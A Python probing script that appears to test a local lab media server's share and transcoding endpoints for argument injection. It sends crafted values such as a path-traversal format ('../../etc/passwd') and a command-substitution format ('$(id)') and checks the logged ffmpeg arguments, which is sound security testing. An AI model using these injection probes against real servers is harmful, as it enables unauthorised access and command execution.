import json, subprocess, time, os, sys, urllib.parse

B = "http://127.0.0.1:4533"
LOG = "/tmp/ffmpeg-argv.log"

def curl(args):
    p = subprocess.run(["curl", "-s", "-m", "25"] + args, capture_output=True)
    return p.stdout

def login():
    out = curl(["-X", "POST", B + "/auth/login", "-H", "Content-Type: application/json",
                "-d", '{"username":"admin","password":"LabPass123!"}'])
    return json.loads(out)["token"]

TOK = login()

def api(path, method="GET", body=None):
    a = ["-X", method, B + path, "-H", "x-nd-authorization: Bearer " + TOK]
    if body is not None:
        a += ["-H", "Content-Type: application/json", "-d", json.dumps(body)]
    return curl(a)

songs = json.loads(api("/api/song?_start=0&_end=20"))
FLAC = [s for s in songs if s["suffix"] == "flac"][0]["id"]
print("FLAC id:", FLAC)

def make_share(fmt=None, bitrate=None):
    body = {"resourceIds": FLAC, "description": "lab"}
    if fmt is not None: body["format"] = fmt
    if bitrate is not None: body["maxBitRate"] = bitrate
    r = api("/api/share", "POST", body)
    print("  share create ->", r[:300])
    return json.loads(r)["id"]

def token_for(share_id):
    m3u = curl([B + "/share/" + share_id + "/m3u"]).decode()
    for line in m3u.splitlines():
        if "/share/s/" in line:
            return line.strip().rsplit("/", 1)[-1]
    return None

def clear_log():
    open(LOG, "w").close()

def read_log():
    try:
        return open(LOG, "rb").read().decode("utf-8", "replace")
    except FileNotFoundError:
        return "(no log)"

def req(url, label, rng=None):
    clear_log()
    out = curl(["-o", "/tmp/out.bin", "-w", "%{http_code} %{size_download}", url])
    time.sleep(0.7)
    log = read_log()
    print("### " + label)
    print("URL:", url)
    print("HTTP:", out.decode())
    print("ARGV:")
    print(log.replace("\x00", " ").replace("\0", " ") if log else "(empty)")
    print()
    return log

print("\n== share 1: format=mp3 maxBitRate=64 ==")
s1 = make_share("mp3", 64)
t1 = token_for(s1)
print("token len", len(t1) if t1 else None)
base = B + "/share/s/" + (t1 or "")

req(base, "baseline no params")
req(base + "?format=mp3", "format=mp3")
req(base + "?format=../../etc/passwd", "format=../../etc/passwd")
req(base + "?format=$(id)", "format=$(id)")
req(base + "?maxBitRate=1", "maxBitRate=1")
req(base + "?timeOffset=-5", "timeOffset=-5")
req(base + "?timeOffset=999999", "timeOffset=999999")
req(base + "?bitrate=1", "bitrate=1")
req(base + "?offset=1", "offset=1")
req(base + "?sampleRate=1&channels=1", "sampleRate/channels")
req(base + "?maxBitRate=1&format=flac&timeOffset=3&bitrate=2&offset=4", "all combined")

print("\n== share 2: format=../../etc/passwd maxBitRate=1 (admin-chosen) ==")
try:
    s2 = make_share("../../etc/passwd", 1)
    t2 = token_for(s2)
    print("token len", len(t2) if t2 else None)
    if t2:
        req(B + "/share/s/" + t2, "payload format share baseline")
except Exception as e:
    print("share2 error:", e)

print("\n== share 3: no format (direct play) ==")
s3 = make_share()
t3 = token_for(s3)
if t3:
    req(B + "/share/s/" + t3 + "?format=mp3&maxBitRate=1", "no-format share with query")

print("\n== subsonic stream with query params (unauth) ==")
clear_log()
out = curl(["-o", "/tmp/out2.bin", "-w", "%{http_code}", B + "/rest/stream?id=" + FLAC + "&format=mp3&maxBitRate=1&timeOffset=2"])
time.sleep(0.5)
print("HTTP:", out.decode(), "ARGV:", read_log().replace("\x00", " ") or "(empty)")
